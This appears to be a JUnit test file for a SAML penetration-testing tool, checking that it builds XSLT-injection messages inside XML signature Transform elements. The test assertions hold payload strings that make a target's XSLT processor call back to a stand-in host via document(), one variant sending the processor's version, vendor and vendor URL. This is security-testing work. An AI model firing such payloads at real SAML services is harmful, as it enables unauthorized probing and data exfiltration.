package application;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.io.StringReader;
import java.net.URISyntaxException;
import javax.xml.parsers.DocumentBuilderFactory;
import org.junit.jupiter.api.Test;
import org.xml.sax.InputSource;

public class SamlXsltTest {

    private static final String SIGNED_MESSAGE = """
            <Response xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
              <ds:Signature><ds:SignedInfo><ds:Reference>
                <ds:Transforms><ds:Transform Algorithm="existing"/></ds:Transforms>
              </ds:Reference></ds:SignedInfo></ds:Signature>
            </Response>
            """;

    @Test
    public void callbackUsesXsltOneAndAlgorithm() throws Exception {
        var message = SamlTabController.createXSLTMessage(SIGNED_MESSAGE, "https://example.com/", SamlTabController.XsltAttack.HTTP_CALLBACK);
        var factory = DocumentBuilderFactory.newInstance();
        factory.setNamespaceAware(true);
        var document = factory.newDocumentBuilder().parse(new InputSource(new StringReader(message)));
        var transforms = document.getElementsByTagNameNS("http://www.w3.org/2000/09/xmldsig#", "Transform");

        assertEquals(2, transforms.getLength());
        assertEquals("http://www.w3.org/TR/1999/REC-xslt-19991116", transforms.item(0).getAttributes().getNamedItem("Algorithm").getNodeValue());
        assertTrue(message.contains("<xsl:stylesheet version=\"1.0\""));
        assertTrue(message.contains("document('https://example.com/xslt-callback.xml')"));
        assertTrue(message.contains("<ds:Transform Algorithm=\"existing\"/>"));
    }

    @Test
    public void processorDetailsUseSeparatePath() throws Exception {
        var message = SamlTabController.createXSLTMessage(SIGNED_MESSAGE, "https://example.com/", SamlTabController.XsltAttack.PROCESSOR_DETAILS_CALLBACK);
        var factory = DocumentBuilderFactory.newInstance();
        factory.setNamespaceAware(true);
        factory.newDocumentBuilder().parse(new InputSource(new StringReader(message)));

        assertTrue(message.contains("system-property('xsl:version')"));
        assertTrue(message.contains("system-property('xsl:vendor')"));
        assertTrue(message.contains("system-property('xsl:vendor-url')"));
        assertTrue(message.contains("concat('https://example.com/', 'version-'"));
        assertTrue(message.contains("'/vendor-url-', $safeVendorUrl, '.xml'"));
        assertTrue(!message.contains("xslt-callback.xml"));
    }

    @Test
    public void unprefixedTransformsStayUnprefixed() throws Exception {
        var message = "<Reference xmlns=\"http://www.w3.org/2000/09/xmldsig#\"><Transforms></Transforms></Reference>";
        var result = SamlTabController.createXSLTMessage(message, "https://example.com", SamlTabController.XsltAttack.HTTP_CALLBACK);

        assertTrue(result.contains("<Transform Algorithm=\"http://www.w3.org/TR/1999/REC-xslt-19991116\">"));
        assertTrue(!result.contains("<ds:Transform"));
    }

    @Test
    public void missingTransformsIsUnsuitable() throws Exception {
        var message = "<ds:Reference xmlns:ds=\"http://www.w3.org/2000/09/xmldsig#\"/>";
        assertNull(SamlTabController.createXSLTMessage(message, "https://example.com", SamlTabController.XsltAttack.HTTP_CALLBACK));
    }

    @Test
    public void collaboratorUrlIsEscapedAndMustBeABaseUrl() throws Exception {
        var result = SamlTabController.createXSLTMessage(SIGNED_MESSAGE, "https://example.com/a'b&c", SamlTabController.XsltAttack.HTTP_CALLBACK);
        var factory = DocumentBuilderFactory.newInstance();
        factory.newDocumentBuilder().parse(new InputSource(new StringReader(result)));

        assertTrue(result.contains("document('https://example.com/a%27b&amp;c/xslt-callback.xml')"));
        assertThrows(URISyntaxException.class, () -> SamlTabController.createXSLTMessage(SIGNED_MESSAGE, "https://example.com/?q=1", SamlTabController.XsltAttack.HTTP_CALLBACK));
    }
}
